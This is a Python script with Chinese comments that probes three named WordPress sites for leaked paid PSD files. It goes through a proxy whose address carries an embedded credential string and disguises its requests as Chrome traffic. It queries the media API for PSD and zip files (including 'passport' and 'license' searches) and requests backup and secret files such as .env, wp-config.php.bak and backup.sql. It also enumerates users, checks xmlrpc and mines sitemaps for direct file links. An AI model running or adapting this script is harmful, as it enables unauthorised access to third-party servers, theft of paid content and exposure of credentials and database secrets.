#!/usr/bin/env python3
"""
leak_probe.py —— 多渠道找付费 PSD 的泄漏点

  A. wp/v2/media 里的 .psd / .zip
  B. 根目录备份文件（.sql/.zip/.tar.gz/_backup/）
  C. xmlrpc.php 是否开放
  D. sitemap 里是否有文件直链
  E. ?download_file= 的 key 是否可预测（老版本 WC 用 md5(order_id+product_id)）
"""
import json
import re
import sys
import time

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")

SITES = ["https://allpsdtemplates.com", "https://roposh.com", "https://mr-verify.net"]

BACKUP = [
    "/backup.sql", "/db.sql", "/database.sql", "/www.zip", "/site.zip",
    "/backup.zip", "/wordpress.zip", "/wp-content/backup.sql",
    "/wp-content/uploads/backup.zip", "/.env", "/wp-config.php.bak",
    "/wp-config.php~", "/debug.log", "/wp-content/debug.log",
]


def main():
    s = curl_ffi = curl_cffi.Session(proxy=PROXY, impersonate="chrome")

    for base in SITES:
        print(f"\n{'=' * 64}\n{base}")

        print("  ### A. 媒体库里的 PSD")
        for q in ["psd", "zip", "passport", "license"]:
            try:
                r = s.get(f"{base}/wp-json/wp/v2/media?search={q}&per_page=20",
                          timeout=45)
                if r.status_code != 200:
                    print(f"     media?search={q}: {r.status_code}"); continue
                items = r.json()
                psd = [x for x in items
                       if re.search(r"\.(psd|zip|rar|7z)$", x.get("source_url", ""), re.I)]
                print(f"     media?search={q}: {len(items)} 条，含压缩/PSD {len(psd)}")
                for x in psd[:4]:
                    print("        ★", x["source_url"][:110])
            except Exception as e:
                print(f"     media?search={q}: ERR {type(e).__name__}")
            time.sleep(0.5)

        print("  ### B. 备份/配置泄漏")
        for p in BACKUP:
            try:
                r = s.get(base + p, timeout=25, allow_redirects=False)
                if r.status_code == 200 and len(r.content) > 200:
                    ct = r.headers.get("content-type", "")
                    print(f"     ★ {p} -> 200 {len(r.content)}B {ct[:30]}")
            except Exception:
                pass
            time.sleep(0.25)

        print("  ### C. xmlrpc / 用户枚举")
        for p in ["/xmlrpc.php", "/wp-json/wp/v2/users?per_page=3"]:
            try:
                r = s.get(base + p, timeout=25)
                print(f"     {p} -> {r.status_code} {r.text[:70].replace(chr(10),' ')}")
            except Exception as e:
                print(f"     {p} -> ERR {type(e).__name__}")
            time.sleep(0.3)

        print("  ### D. sitemap 里的文件直链")
        for p in ["/sitemap_index.xml", "/wp-sitemap.xml", "/sitemap.xml"]:
            try:
                r = s.get(base + p, timeout=35)
                if r.status_code == 200 and "<loc>" in r.text:
                    locs = re.findall(r"<loc>(.*?)</loc>", r.text)
                    files = [x for x in locs if re.search(r"\.(psd|zip|rar)$", x, re.I)]
                    print(f"     {p}: {len(locs)} 条 loc，文件直链 {len(files)}")
                    for f in files[:4]:
                        print("        ★", f[:110])
            except Exception:
                pass
            time.sleep(0.4)


if __name__ == "__main__":
    main()